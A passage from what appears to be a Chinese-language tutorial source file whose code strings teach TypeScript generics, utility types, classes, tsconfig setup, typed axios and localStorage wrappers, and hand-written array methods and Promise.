  pop(): T | undefined { return this.items.pop() }
  peek(): T | undefined { return this.items[this.items.length - 1] }
}
const numStack = new Stack<number>()
numStack.push(1); numStack.push(2)
console.log('Stack peek:', numStack.peek())  // 2

// ═══ ③ 泛型约束（extends） ═══
// 约束泛型必须有某个属性
interface HasLength { length: number }
function logLength<T extends HasLength>(arg: T): T {
  console.log('length:', arg.length)
  return arg
}
logLength('hello')        // length: 5
logLength([1, 2, 3])      // length: 3
// logLength(123)          // ❌ number 没有 length

// 约束泛型参数之间有关联
function getProperty<T, K extends keyof T>(obj: T, key: K): T[K] {
  return obj[key]
}
const u = { name: '张三', age: 28 }
console.log('getProp name:', getProperty(u, 'name'))  // ✅ "张三"
// getProperty(u, 'email')  // ❌ 'email' 不在 keyof u 中

// ═══ ④ 泛型工具类型（最实用） ═══
// 以下全是 TS 内置的，理解它们就能写出高级泛型

interface Task {
  id: number
  title: string
  description: string
  completed: boolean
  createdAt: Date
}

// Partial<T>    — 所有属性变可选
type PartialTask = Partial<Task>
// { id?: number; title?: string; description?: string; ... }

// Required<T>   — 所有属性变必选
type RequiredTask = Required<Partial<Task & { tags?: string[] }>>
// tags 变必选！

// Readonly<T>   — 所有属性变只读
type ReadonlyTask = Readonly<Task>
// { readonly id: number; readonly title: string; ... }

// Pick<T, K>    — 从 T 中取指定的属性
type TaskSummary = Pick<Task, 'id' | 'title' | 'completed'>
// { id: number; title: string; completed: boolean }

// Omit<T, K>    — 从 T 中排除指定的属性
type TaskWithoutDates = Omit<Task, 'createdAt'>
// { id: number; title: string; description: string; completed: boolean }

// Record<K, V>  — 创建一个对象类型，键为 K 值类型为 V
type TaskStatus = 'todo' | 'done'
type TaskMap = Record<TaskStatus, Task[]>
// { todo: Task[]; done: Task[] }

// Extract<T, U> — 从 T 中取出可赋值给 U 的类型
type StringKeys = Extract<'a' | 1 | 'b' | 2, string>  // 'a' | 'b'

// Exclude<T, U> — 从 T 中排除可赋值给 U 的类型
type NonNull = Exclude<string | number | null | undefined, null | undefined>
// string | number

// ReturnType<F> — 取函数返回值类型
type GreetReturn = ReturnType<typeof greet>
// string

// Parameters<F> — 取函数参数类型（元组）
type GreetParams = Parameters<typeof greet>
// [name: string, greeting?: string, ...tags: string[]]

// NonNullable<T> — 从联合类型中排除 null/undefined
type SafeType = NonNullable<string | null | undefined>  // string

console.log('✅ 泛型 + 工具类型完成')`

const codeS9_4 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  TS 类体系 — JS class + 静态类型 = 企业级 OOP                ║
 * ║  修饰符 / 抽象类 / 接口实现 / 装饰器（Stage 3 ECMA）           ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① 修饰符 — public / protected / private / readonly ═══
// TS 编译为 JS 时，修饰符会被移除（编译时检查）
class Animal {
  // 简写：在构造器参数前加修饰符 = 声明属性 + 赋值
  constructor(
    public name: string,           // 公有（默认），任何地方可访问
    protected age: number,         // 子类和自身可访问
    private _id: string,           // 只能自身访问（真正的私有，编译后变 #）
    readonly species: string       // 只读
  ) {}

  // getter/setter — 对 _id 做受控访问
  get id(): string { return this._id }
  set id(val: string) {
    if (val.length < 3) throw new Error('ID 至少3位')
    this._id = val
  }

  // 方法默认 public
  speak(): string { return \`\${this.name} 叫了一声\` }

  // protected 方法，子类可见
  protected move(): string { return \`\${this.name} 移动了\` }
}

const cat = new Animal('咪咪', 3, 'CAT001', '猫科')
console.log('cat.name:', cat.name)       // ✅ public
// console.log(cat.age)                  // ❌ protected
// console.log(cat._id)                  // ❌ private

// ═══ ② 继承 + 方法重写 ═══
class Dog extends Animal {
  constructor(name: string, age: number, id: string, public breed: string) {
    super(name, age, id, '犬科')
  }
  // 重写 speak（推荐加 override 关键字）
  speak(): string { return \`\${this.name} 汪汪叫！\` }
  // 子类可访问 protected 成员
  showAge(): string { return \`\${this.name} 年龄: \${this.age}\` }
}
const dog = new Dog('旺财', 5, 'DOG001', '拉布拉多')
console.log('dog.speak():', dog.speak()) // "旺财 汪汪叫！"
console.log('dog.showAge():', dog.showAge()) // "旺财 年龄: 5"

// ═══ ③ 抽象类（abstract）— 定义规范，不能直接实例化 ═══
abstract class Shape {
  abstract area(): number         // 子类必须实现
  abstract perimeter(): number    // 子类必须实现
  describe(): string {
    return \`面积: \${this.area()}, 周长: \${this.perimeter()}\`
  }
}

class Circle extends Shape {
  constructor(private radius: number) { super() }
  area(): number { return Math.PI * this.radius ** 2 }
  perimeter(): number { return 2 * Math.PI * this.radius }
}
const circle = new Circle(5)
console.log('circle:', circle.describe()) // "面积: 78.54, 周长: 31.42"
// new Shape()  // ❌ 不能实例化抽象类

// ═══ ④ 接口实现（implements）— 约束类的结构 ═══
interface Flyable { fly(): string }
interface Swimmable { swim(): string }

class Duck implements Flyable, Swimmable {
  fly() { return '鸭子飞了' }
  swim() { return '鸭子游了' }
}

// ═══ ⑤ 装饰器（Decorators — Stage 3 实验性，需 tsconfig 开启） ═══
// 装饰器是一种特殊声明，可附加到类/方法/属性/参数上
// 
// 1. 类装饰器
// function sealed(constructor: Function) {
//   Object.seal(constructor)
//   Object.seal(constructor.prototype)
// }
// @sealed
// class SealedClass {}

// 2. 方法装饰器
// function log(target: any, key: string, descriptor: PropertyDescriptor) {
//   const original = descriptor.value
//   descriptor.value = function (...args: any[]) {
//     console.log(\`调用 \${key}(\${args})\`)
//     return original.apply(this, args)
//   }
// }

// 3. 属性装饰器 / 参数装饰器 — 常用于依赖注入框架

console.log('✅ TS 类体系 + 抽象类 + 装饰器完成')`

const codeS9_5 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  TS 7.0 最新特性 + 严格模式配置 + Vite+TS 项目工程化          ║
 * ║  TS 7（2026-07-08 发布）：Go 重写编译器，10x 编译速度         ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① TS 7.0 新特性 ═══

// ── 1. Go 重写编译器（tsgo） ──
// npx tsgo --noEmit   # 10x 速度！原生并行构建
// TypeScript 7 的编译器用 Go 语言重写，大幅提升性能

// ── 2. strict 现在默认开启！（之前默认 false） ──
// 创建新项目时 tsconfig.json 自动启用 strict

// ── 3. module: "esnext" 现在默认值 ──
// 不再需要手动设置 module 选项

// ── 4. #private 类字段类型推断增强 ──
class Counter7 {
  #count: number = 0      // TS 7 更智能推断 private 字段
  increment() { this.#count++ }
  get value(): number { return this.#count }
}

// ── 5. 更好的类型收窄（控制流分析增强） ──
function process(val: string | number | null) {
  if (val === null) return
  // TS 7 自动收窄为 string | number
  if (typeof val === 'string') {
    val.toUpperCase()  // string
  } else {
    val.toFixed(2)     // number ✅
  }
}

// ── 6. 性能：JSDoc 类型检查提速 ──
// JSDoc TS 项目（.js + @type 注释）编译速度大幅提升

// ═══ ② tsconfig.json 核心配置（生产级推荐） ═══
// tsconfig.json 完整配置示例（Vue3 + TS 项目用）
/*
{
  "compilerOptions": {
    // ═══ 严格模式（全部开启！） ═══
    "strict": true,                       // 开启所有严格检查（TS 7 默认）
    "noUncheckedIndexedAccess": true,     // 索引访问加 undefined 类型
    "noImplicitOverride": true,           // override 关键字必写
    "noPropertyAccessFromIndexSignature": true, // 禁止括号访问
    "exactOptionalPropertyTypes": true,   // 精确可选类型

    // ═══ 模块相关 ═══
    "module": "esnext",                   // TS 7 默认
    "moduleResolution": "bundler",        // Vite 推荐
    "resolveJsonModule": true,            // 允许 import JSON
    "esModuleInterop": true,              // CommonJS 兼容

    // ═══ 目标版本 ═══
    "target": "ES2023",
    "lib": ["ES2023", "DOM", "DOM.Iterable"],

    // ═══ 路径别名 ═══
    "baseUrl": ".",
    "paths": {
      "@/*": ["src/*"]                    // import from '@/components/...'
    },

    // ═══ 其他 ═══
    "skipLibCheck": true,                 // 跳过 .d.ts 检查（提升速度）
    "isolatedModules": true,              // Vite 要求
    "jsx": "preserve",                    // JSX 由 Vue 编译器处理
    "types": ["vite/client"],             // Vite 类型声明
  },
  "include": ["src/**/*", "env.d.ts"],
  "exclude": ["node_modules", "dist"]
}
*/
// 以上是 Vue3 + Vite + TS 项目的标准 tsconfig.json 配置

// ═══ ③ Vite + TS 项目工程结构 ═══
/*
my-vue3-ts-app/
├── src/
│   ├── api/            # axios 请求封装 + 类型定义
│   │   ├── request.ts  # 统一请求实例
│   │   └── types.ts    # API 响应类型
│   ├── components/     # 组件
│   ├── composables/    # 组合式函数
│   ├── stores/         # Pinia store
│   ├── types/          # 全局类型定义
│   │   └── global.d.ts # declare module / 全局声明
│   ├── utils/          # 工具函数（类型化！）
│   │   ├── storage.ts  # localStorage 封装
│   │   └── format.ts   # 数据格式化
│   ├── App.vue
│   └── main.ts
├── env.d.ts            # Vite 环境类型声明
├── tsconfig.json       # TS 配置
├── tsconfig.node.json  # Node 端（vite.config）TS 配置
├── vite.config.ts      # Vite 配置（也享受 TS 类型提示）
└── package.json
*/

console.log('✅ TS 7 特性 + 工程配置完成')`

const codeS9_6 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  JS → TS 迁移实战 + axios 类型封装 + Storage 类型封装         ║
 * ║  真正"用起来"的 TS，不止是学语法                               ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ ① JS 项目无痛迁移 TS 的 5 步法 ═══
/*
 * 第 1 步：安装依赖
 *   npm i -D typescript @types/node
 *
 * 第 2 步：创建 tsconfig.json
 *   npx tsc --init（TS 7 会自动生成 strict=true 的配置）
 *   添加 "allowJs": true  // 允许 JS 文件共存
 *   添加 "checkJs": false // 暂时不检查 JS 文件
 *
 * 第 3 步：逐个文件重命名 .js → .ts
 *   从"叶子"开始：工具函数 → 组件 → 路由 → store → 入口
 *
 * 第 4 步：补类型（先用 any 过渡，渐进去 any 化）
 *   ① 工具函数：加参数/返回值类型
 *   ② API 接口：定义请求/响应类型
 *   ③ 组件 Props/Emits：defineProps<{}>() / defineEmits<{}>()
 *
 * 第 5 步：启用严格检查
 *   "strict": true → 逐个修报错 → 最终严格模式
 */

// ═══ ② axios 类型封装（生产级） ═══
// ═══ 文件: src/api/request.ts ═══

// ----- 类型定义 -----
interface ApiResponse<T = unknown> {
  code: number
  data: T
  message: string
}

interface PaginatedData<T> {
  list: T[]
  total: number
  page: number
  pageSize: number
}

interface UserInfo {
  id: number
  name: string
  email: string
  role: 'admin' | 'editor' | 'viewer'
  avatar?: string
}

interface LoginParams {
  username: string
  password: string
  remember?: boolean
}

interface LoginResult {
  token: string
  user: UserInfo
  expiresIn: number
}

// ----- 创建 axios 实例 -----
// import axios, { AxiosInstance, AxiosRequestConfig } from 'axios'
//
// const http: AxiosInstance = axios.create({
//   baseURL: import.meta.env.VITE_API_BASE_URL,
//   timeout: 10000,
//   headers: { 'Content-Type': 'application/json' },
// })
//
// // 请求拦截器：自动带 token
// http.interceptors.request.use((config) => {
//   const token = localStorage.getItem('token')
//   if (token) config.headers.Authorization = \`Bearer \${token}\`
//   return config
// })
//
// // 响应拦截器：统一错误处理、token 过期自动刷新
// http.interceptors.response.use(
//   (res) => {
//     const data = res.data as ApiResponse
//     if (data.code !== 0) {
//       console.error(data.message)
//       return Promise.reject(new Error(data.message))
//     }
//     return res
//   },
//   (err) => {
//     if (err.response?.status === 401) {
//       // 跳登录页
//     }
//     return Promise.reject(err)
//   }
// )

// ----- 类型安全的 API 调用函数 -----
// ✅ 每个请求都带完整类型！
//
// // 登录
// export function loginApi(params: LoginParams) {
//   return http.post<ApiResponse<LoginResult>>('/auth/login', params)
// }
// // 使用：
// // const { data } = await loginApi({ username: 'admin', password: '123' })
// // data.data.token ✅ 类型安全
//
// // 获取用户列表（分页）
// export function getUserList(params: { page: number; pageSize: number; keyword?: string }) {
//   return http.get<ApiResponse<PaginatedData<UserInfo>>>('/users', { params })
// }
// // const { data } = await getUserList({ page: 1, pageSize: 10 })
// // data.data.list[0].name ✅
//
// // 更新用户（Partial 只传需要更新的字段）
// export function updateUser(id: number, data: Partial<Omit<UserInfo, 'id'>>) {
//   return http.put<ApiResponse<UserInfo>>(\`/users/\${id}\`, data)
// }
// // updateUser(1, { name: '新名字' })  ✅ 只传 name 就够了
//
// // 删除用户
// export function deleteUser(id: number) {
//   return http.delete<ApiResponse<null>>(\`/users/\${id}\`)
// }

// ═══ ③ Storage 类型封装（localStorage/sessionStorage） ═══
// ═══ 文件: src/utils/storage.ts ═══

// 定义可序列化的值类型
type StorageValue = string | number | boolean | object | null | undefined

// 泛型 Storage 类 — 一次封装，到处类型安全
export class TypedStorage<T extends StorageValue> {
  constructor(private key: string, private defaultValue?: T) {}

  get(): T | undefined {
    try {
      const raw = localStorage.getItem(this.key)
      if (raw === null) return this.defaultValue
      return JSON.parse(raw) as T
    } catch {
      return this.defaultValue
    }
  }

  set(value: T): void {
    localStorage.setItem(this.key, JSON.stringify(value))
  }

  remove(): void {
    localStorage.removeItem(this.key)
  }

  // 响应式更新（可选，配合 Vue ref 使用）
  // watch(() => this.get(), (val) => { /* ... */ })
}

// ----- 使用示例 -----
// 1. 用户 token
// const tokenStorage = new TypedStorage<string>('app_token')
// tokenStorage.set('eyJhbGciOi...')
// const token = tokenStorage.get()  // string | undefined ✅

// 2. 用户偏好设置（对象类型）
// interface UserSettings {
//   theme: 'light' | 'dark'
//   language: 'zh-CN' | 'en-US'
//   fontSize: number
// }
// const defaultSettings: UserSettings = { theme: 'light', language: 'zh-CN', fontSize: 14 }
// const settingsStorage = new TypedStorage<UserSettings>('user_settings', defaultSettings)
// const settings = settingsStorage.get()!
// console.log(settings.theme)  // ✅ 类型安全

// 3. 带过期时间的缓存 Storage
export class CachedStorage<T extends StorageValue> extends TypedStorage<{ data: T; expiresAt: number }> {
  setWithTTL(value: T, ttlMs: number): void {
    this.set({ data: value, expiresAt: Date.now() + ttlMs })
  }

  getValid(): T | undefined {
    const cached = this.get()
    if (!cached || cached.expiresAt < Date.now()) {
      this.remove()
      return undefined
    }
    return cached.data
  }
}
// const cacheStorage = new CachedStorage<UserInfo[]>('user_cache')
// cacheStorage.setWithTTL(userList, 5 * 60 * 1000)  // 5分钟缓存
// const cachedUsers = cacheStorage.getValid()  // UserInfo[] | undefined ✅

// ═══ ④ JS → TS 迁移的常见 TS 错误速查 ═══
/*
 * 错误: "X is possibly 'undefined'"
 *   → 修复: if(x) { x.method() } 或 x?.method() 或 x!.method()
 *
 * 错误: "Property 'foo' does not exist on type '{}'"
 *   → 修复: 定义 interface 或 type，指定对象结构
 *
 * 错误: "Type 'X' is not assignable to type 'Y'"
 *   → 修复: 检查类型定义或使用类型断言
 *
 * 错误: "Cannot find module '@/utils/foo'"
 *   → 修复: tsconfig.json 添加 paths 映射
 */

console.log('✅ JS→TS 迁移 + axios 封装 + Storage 封装完成')`

const codeS9_practice = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  🛠 阶段 9 配套实操 — axios 类型封装 + Storage 类型封装      ║
 * ║  为后续 Vue3 项目做准备的生产级 TS 工具模块                    ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══════════════════════════════════════════════
// 项目 1：axios 类型封装（文件：src/api/request.ts）
// 可直接用于 Vue3 + TS 项目，复制即用
// ═══════════════════════════════════════════════

// ── 通用类型定义 ──
interface ApiResponse<T = unknown> {
  code: number
  data: T
  message: string
}

interface PaginatedData<T> {
  list: T[]
  total: number
  page: number
  pageSize: number
}

interface PageParams {
  page: number
  pageSize: number
  keyword?: string
}

// ── 业务类型定义 ──
interface UserInfo {
  id: number
  name: string
  email: string
  role: 'admin' | 'editor' | 'viewer'
  avatar?: string
  createdAt: string
}

interface LoginParams {
  username: string
  password: string
  remember?: boolean
}

interface LoginResult {
  token: string
  user: UserInfo
  expiresIn: number
}

// ── 创建 axios 实例 ──
// import axios, { AxiosInstance, AxiosError } from 'axios'
//
// const http: AxiosInstance = axios.create({
//   baseURL: import.meta.env.VITE_API_BASE_URL || '/api',
//   timeout: 15000,
//   headers: { 'Content-Type': 'application/json' },
// })
//
// // 请求拦截器：自动注入 token
// http.interceptors.request.use(
//   (config) => {
//     const token = localStorage.getItem('access_token')
//     if (token && config.headers) {
//       config.headers.Authorization = \`Bearer \${token}\`
//     }
//     return config
//   },
//   (error) => Promise.reject(error)
// )
//
// // 响应拦截器：统一错误处理 + token 过期自动刷新
// let isRefreshing = false
// let refreshSubscribers: Array<(token: string) => void> = []
//
// http.interceptors.response.use(
//   (res) => {
//     const data = res.data as ApiResponse
//     // 业务状态码非 0 视为错误
//     if (data.code !== 0) {
//       console.error(\`[API Error] \${data.message}\`)
//       return Promise.reject(new Error(data.message || '请求失败'))
//     }
//     return res
//   },
//   async (error: AxiosError<ApiResponse>) => {
//     const { config, response } = error
//     if (!config) return Promise.reject(error)
//
//     // 401 未登录 → 尝试刷新 token
//     if (response?.status === 401 && !config.url?.includes('/auth/refresh')) {
//       if (!isRefreshing) {
//         isRefreshing = true
//         try {
//           const newToken = await refreshToken()
//           refreshSubscribers.forEach(cb => cb(newToken))
//           refreshSubscribers = []
//           config.headers.Authorization = \`Bearer \${newToken}\`
//           return http(config)  // 用新 token 重试原请求
//         } catch {
//           localStorage.removeItem('access_token')
//           window.location.href = '/login'
//           return Promise.reject(error)
//         } finally {
//           isRefreshing = false
//         }
//       } else {
//         // 正在刷新 → 把请求挂起，等刷新完再发
//         return new Promise(resolve => {
//           refreshSubscribers.push((token: string) => {
//             config.headers.Authorization = \`Bearer \${token}\`
//             resolve(http(config))
//           })
//         })
//       }
//     }
//
//     // 其他错误统一提示
//     console.error(\`[HTTP \${response?.status}]\`, error.message)
//     return Promise.reject(error)
//   }
// )
//
// async function refreshToken(): Promise<string> {
//   const res = await http.post<ApiResponse<{ token: string }>>('/auth/refresh')
//   const newToken = res.data.data.token
//   localStorage.setItem('access_token', newToken)
//   return newToken
// }

// ── API 接口函数（全部带完整类型，IDE 有智能提示） ──
//
// // 登录
// export const loginApi = (params: LoginParams) =>
//   http.post<ApiResponse<LoginResult>>('/auth/login', params)
//
// // 获取用户分页列表
// export const getUserListApi = (params: PageParams) =>
//   http.get<ApiResponse<PaginatedData<UserInfo>>>('/users', { params })
//
// // 获取单个用户
// export const getUserApi = (id: number) =>
//   http.get<ApiResponse<UserInfo>>(\`/users/\${id}\`)
//
// // 创建用户
// export const createUserApi = (data: Omit<UserInfo, 'id' | 'createdAt'>) =>
//   http.post<ApiResponse<UserInfo>>('/users', data)
//
// // 更新用户（Partial：只传要改的字段）
// export const updateUserApi = (id: number, data: Partial<Omit<UserInfo, 'id' | 'createdAt'>>) =>
//   http.put<ApiResponse<UserInfo>>(\`/users/\${id}\`, data)
//
// // 删除用户
// export const deleteUserApi = (id: number) =>
//   http.delete<ApiResponse<null>>(\`/users/\${id}\`)
//
// // 批量删除
// export const batchDeleteUsersApi = (ids: number[]) =>
//   http.post<ApiResponse<null>>('/users/batch-delete', { ids })
//
// // 使用示例（在 Vue 组件中）：
// // import { loginApi, getUserListApi } from '@/api/request'
// //
// // const { data } = await loginApi({ username: 'admin', password: '123' })
// // console.log(data.data.user.name)  // ✅ 类型安全，IDE 自动补全！
// //
// // const { data: listData } = await getUserListApi({ page: 1, pageSize: 20 })
// // listData.data.list.forEach(user => console.log(user.email))  // ✅

// ═══════════════════════════════════════════════
// 项目 2：Storage 类型封装（文件：src/utils/storage.ts）
// localStorage / sessionStorage 全面类型安全封装
// ═══════════════════════════════════════════════

type StorageValue = string | number | boolean | object | null

// ── 基础 TypedStorage ──
class TypedStorage<T extends StorageValue> {
  private storage: Storage

  constructor(
    private key: string,
    private defaultValue?: T,
    storageType: 'local' | 'session' = 'local'
  ) {
    this.storage = storageType === 'local' ? localStorage : sessionStorage
  }

  get(): T | undefined {
    try {
      const raw = this.storage.getItem(this.key)
      if (raw === null) return this.defaultValue

      // 自动识别类型：如果是简单类型就直接转换
      const parsed = JSON.parse(raw)
      // 检测是否为序列化后的字符串包装
      if (typeof parsed === 'string' && parsed !== raw) {
        return raw as unknown as T  // 直接存的是字符串
      }
      return parsed as T
    } catch {
      // JSON 解析失败 → 回退返回原始字符串
      const raw = this.storage.getItem(this.key)
      return raw !== null ? (raw as unknown as T) : this.defaultValue
    }
  }

  set(value: T): void {
    if (value === null || value === undefined) {
      this.remove()
      return
    }
    this.storage.setItem(this.key,
      typeof value === 'string' ? value : JSON.stringify(value)
    )
  }

  remove(): void { this.storage.removeItem(this.key) }

  // 检查是否存在
  has(): boolean { return this.storage.getItem(this.key) !== null }
}

// ── 带过期时间的 CachedStorage ──
interface CacheEntry<T> { data: T; expiresAt: number }

class CachedStorage<T extends StorageValue> extends TypedStorage<CacheEntry<T>> {
  /**
   * 写入数据并设置过期时间
   * @param ttlMs 有效时长（毫秒）— 超时后 get() 返回 undefined
   */
  setWithTTL(value: T, ttlMs: number): void {
    this.set({ data: value, expiresAt: Date.now() + ttlMs })
  }

  /** 获取有效数据（过期自动清除 + 返回 undefined） */
  getValid(): T | undefined {
    const cached = super.get()
    if (!cached || cached.expiresAt < Date.now()) {
      this.remove()
      return undefined
    }
    return cached.data
  }
}

// ── 使用示例 ──
//
// // 1. 简单 token 存储
// const tokenStore = new TypedStorage<string>('access_token')
// tokenStore.set('eyJhbGciOi...')
// const token = tokenStore.get()  // string | undefined ✅
//
// // 2. 用户设置（对象类型）
// interface UserSettings {
//   theme: 'light' | 'dark'
//   language: 'zh-CN' | 'en-US'
//   fontSize: number
// }
// const settingsStore = new TypedStorage<UserSettings>(
//   'user_settings',
//   { theme: 'light', language: 'zh-CN', fontSize: 14 }
// )
// const settings = settingsStore.get()!
// console.log(settings.theme)  // ✅ 类型安全，IDE 自动补全所有属性
// settings.fontSize = 16
// settingsStore.set(settings)  // 持久化
//
// // 3. SessionStorage（关闭标签页即清除）
// const tempData = new TypedStorage<string>('temp_form_data', '', 'session')
// tempData.set('草稿内容...')
//
// // 4. 带过期时间的缓存
// interface CacheUser extends UserInfo {}
// const userCache = new CachedStorage<CacheUser[]>('user_list_cache')
// userCache.setWithTTL(users, 5 * 60 * 1000)  // 5 分钟有效期
// const cachedUsers = userCache.getValid()
// if (cachedUsers) {
//   console.log('命中缓存:', cachedUsers.length, '条数据')
// } else {
//   console.log('缓存已过期，重新请求...')
// }

// ═══════════════════════════════════════════════
// 项目 3：综合练习 — 完整登录 + 用户管理场景
// ═══════════════════════════════════════════════

// 模拟一个完整的登录 → 管理流程（展示 TS 类型系统的价值）
//
// // 1. 创建 storage 实例
// const tokenStore = new TypedStorage<string>('access_token')
// const rememberStore = new TypedStorage<{ username: string }>('remember_user')
//
// // 2. 登录（完整的类型流程）
// async function doLogin(params: LoginParams): Promise<LoginResult> {
//   // const { data } = await loginApi(params)
//   // tokenStore.set(data.data.token)  // ✅ TS 确保 token 是 string
//   // if (params.remember) {
//   //   rememberStore.set({ username: params.username })
//   // }
//   // return data.data  // ✅ 自动推断类型
// }
//
// // 3. 获取用户列表（分页 + 泛型约束）
// async function loadUsers(page: number, keyword?: string): Promise<{
//   list: UserInfo[]
//   total: number
// }> {
//   // const { data } = await getUserListApi({ page, pageSize: 20, keyword })
//   // return data.data  // ✅ 类型自动匹配
// }
//
// console.log('✅ 阶段9实操：axios 类型封装 + Storage 类型封装 + 综合练习完成')
//
// // ═══ 阶段 9 能力自检清单 ═══
// // ✓ 能写 7 种基础类型 + any/unknown 的区别和使用场景
// // ✓ 能用 union / intersection / literal 定义复杂类型
// // ✓ 能用 interface（extends/合并）和 type 描述对象结构
// // ✓ 能用函数重载处理多类型入参场景
// // ✓ 能用泛型编写可复用的类型安全工具函数
// // ✓ 能使用 12 个内置工具类型（Partial/Required/Readonly/Pick/Omit/Record/Extract/Exclude/ReturnType/Parameters/NonNullable/Awaited）
// // ✓ 能用 class + abstract + implements + decorators 构建企业级 OOP
// // ✓ 能配置 tsconfig.json 严格模式 + paths 别名
// // ✓ 能搭建 Vite + TS 标准项目工程结构
// // ✓ 能按 5 步法将 JS 项目逐步迁移到 TS
// // ✓ 能封装类型安全的 axios 请求模块（含拦截器/token 刷新）
// // ✓ 能手写 TypedStorage / CachedStorage 泛型封装
// // ✓ 为后续 Vue3 项目开发打下坚实的 TS 基础
// `;


// ==================== 阶段 10：手写 API & 设计模式 & 响应式原理 代码常量 ====================

const codeS10_1 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  10.1 手写原生 JS 方法（从 API 使用者到原理理解者）            ║
 * ║  forEach/map/filter/reduce → Promise/New → 深拷贝/防抖节流    ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ════════════════════════════════════════════
// 一、手写数组高阶方法（理解回调机制）
// ════════════════════════════════════════════

// ── ① 手写 forEach ──
Array.prototype.myForEach = function <T>(
  this: T[],
  callback: (elem: T, index: number, arr: T[]) => void
): void {
  for (let i = 0; i < this.length; i++) {
    if (i in this) {  // 跳过稀疏数组的空槽（如 [1,,3]）
      callback(this[i], i, this)
    }
  }
}
// [1, 2, 3].myForEach((n, i) => console.log(\`[\${i}]=\${n}\`))

// ── ② 手写 map（返回新数组） ──
Array.prototype.myMap = function <T, U>(
  this: T[],
  callback: (elem: T, index: number, arr: T[]) => U
): U[] {
  const result: U[] = new Array(this.length)
  for (let i = 0; i < this.length; i++) {
    if (i in this) result[i] = callback(this[i], i, this)
  }
  return result
}
// console.log([1, 2, 3].myMap(n => n * 2))  // [2, 4, 6]

// ── ③ 手写 filter ──
Array.prototype.myFilter = function <T>(
  this: T[],
  callback: (elem: T, index: number, arr: T[]) => boolean
): T[] {
  const result: T[] = []
  for (let i = 0; i < this.length; i++) {
    if (i in this && callback(this[i], i, this)) result.push(this[i])
  }
  return result
}
// console.log([1, 2, 3, 4].myFilter(n => n % 2 === 0))  // [2, 4]

// ── ④ 手写 reduce（最强大的数组方法） ──
// 核心：维护一个累加器 accumulator，遍历时不断更新
Array.prototype.myReduce = function <T, U>(
  this: T[],
  callback: (acc: U, elem: T, index: number, arr: T[]) => U,
  initialValue?: U
): U {
  let startIndex = 0
  let accumulator: U

  if (arguments.length < 2) {
    // 无初始值 → 取数组第一个元素作为初始值
    if (this.length === 0) throw new TypeError('空数组且无初始值')
    while (startIndex < this.length && !(startIndex in this)) startIndex++
    if (startIndex >= this.length) throw new TypeError('空数组且无初始值')
    accumulator = this[startIndex++] as unknown as U
  } else {
    accumulator = initialValue!
  }

  for (let i = startIndex; i < this.length; i++) {
    if (i in this) {
      accumulator = callback(accumulator, this[i], i, this)
    }
  }
  return accumulator
}
// console.log([1, 2, 3, 4].myReduce((a, b) => a + b, 0))  // 10
// console.log(['a', 'b', 'c'].myReduce((obj, char) => ({ ...obj, [char]: char.charCodeAt(0) }), {} as Record<string,number>))

// ════════════════════════════════════════════
// 二、手写 Promise（符合 Promise/A+ 规范简化版）
// ════════════════════════════════════════════

enum PromiseState { PENDING, FULFILLED, REJECTED }

class MyPromise<T = unknown> {
  private state = PromiseState.PENDING
  private value: T | undefined
  private reason: any
  // 异步回调队列 — 解决「resolve 先于 then」的问题
  private onFulfilledCallbacks: ((value: T) => void)[] = []
  private onRejectedCallbacks: ((reason: any) => void)[] = []

  constructor(executor: (resolve: (val: T) => void, reject: (r: any) => void) => void) {
    const resolve = (value: T) => {
      if (this.state !== PromiseState.PENDING) return
      this.state = PromiseState.FULFILLED
      this.value = value
      this.onFulfilledCallbacks.forEach(fn => fn(value))
    }
    const reject = (reason: any) => {
      if (this.state !== PromiseState.PENDING) return
      this.state = PromiseState.REJECTED
      this.reason = reason
      this.onRejectedCallbacks.forEach(fn => fn(reason))
    }
    try { executor(resolve, reject) }
    catch (e) { reject(e) }
  }

  // then 返回新 Promise（链式调用关键）
  then(onFulfilled?: (val: T) => any, onRejected?: (reason: any) => any): MyPromise {
    const wrap = (cb?: Function) => (val: any) => {
      try { return cb ? cb(val) : val }
      catch (e) { throw e }
    }
    return new MyPromise((resolve, reject) => {
      if (this.state === PromiseState.FULFILLED) {
        microtask(() => resolve(wrap(onFulfilled)(this.value)))
      } else if (this.state === PromiseState.REJECTED) {
        microtask(() => {
          try { if (onRejected) resolve(wrap(onRejected)(this.reason)); else reject(this.reason) }
          catch (e) { reject(e) }
        })
      } else {
        this.onFulfilledCallbacks.push(val => microtask(() => resolve(wrap(onFulfilled)(val))))
        this.onRejectedCallbacks.push(reason => microtask(() => {
          try { if (onRejected) resolve(wrap(onRejected)(reason)); else reject(reason) }
          catch (e) { reject(e) }
        }))
      }
    })
  }
  catch(onRejected: (reason: any) => any) { return this.then(undefined, onRejected) }
}
function microtask(fn: () => void) { queueMicrotask(fn) }

// 测试
new MyPromise<string>((resolve) => {
  setTimeout(() => resolve('MyPromise 成功!'), 100)
}).then(val => console.log('MyPromise:', val))

// ════════════════════════════════════════════
// 三、手写 new 关键字 — 4 步执行流程
// ════════════════════════════════════════════
function myNew<T>(constructor: new (...args: any[]) => T, ...args: any[]): T {
  // ① 创建新对象，原型指向 constructor.prototype
  const obj = Object.create(constructor.prototype as object)
  // ② 执行构造函数，this 绑定到新对象
  const result = constructor.apply(obj, args)
  // ③ 如果构造函数返回对象 → 返回该对象；否则返回新对象
  return (typeof result === 'object' && result !== null) ? result : obj
}
// function Person(name: string) { this.name = name }
// const p = myNew(Person, '张三')

// ════════════════════════════════════════════
// 四、手写 instanceof — 沿原型链向上查找
// ════════════════════════════════════════════
function myInstanceof(obj: object, constructor: Function): boolean {
  let proto = Object.getPrototypeOf(obj)
  while (proto) {
    if (proto === constructor.prototype) return true
    proto = Object.getPrototypeOf(proto) // 沿着 __proto__ 链往上走
  }
  return false
}
// console.log(myInstanceof([], Array))   // true
// console.log(myInstanceof([], Object))  // true
// console.log(myInstanceof({}, Array))   // false

// ════════════════════════════════════════════
// 五、手写深拷贝（处理数组/对象/Date/RegExp/Set/Map/循环引用）
// ════════════════════════════════════════════
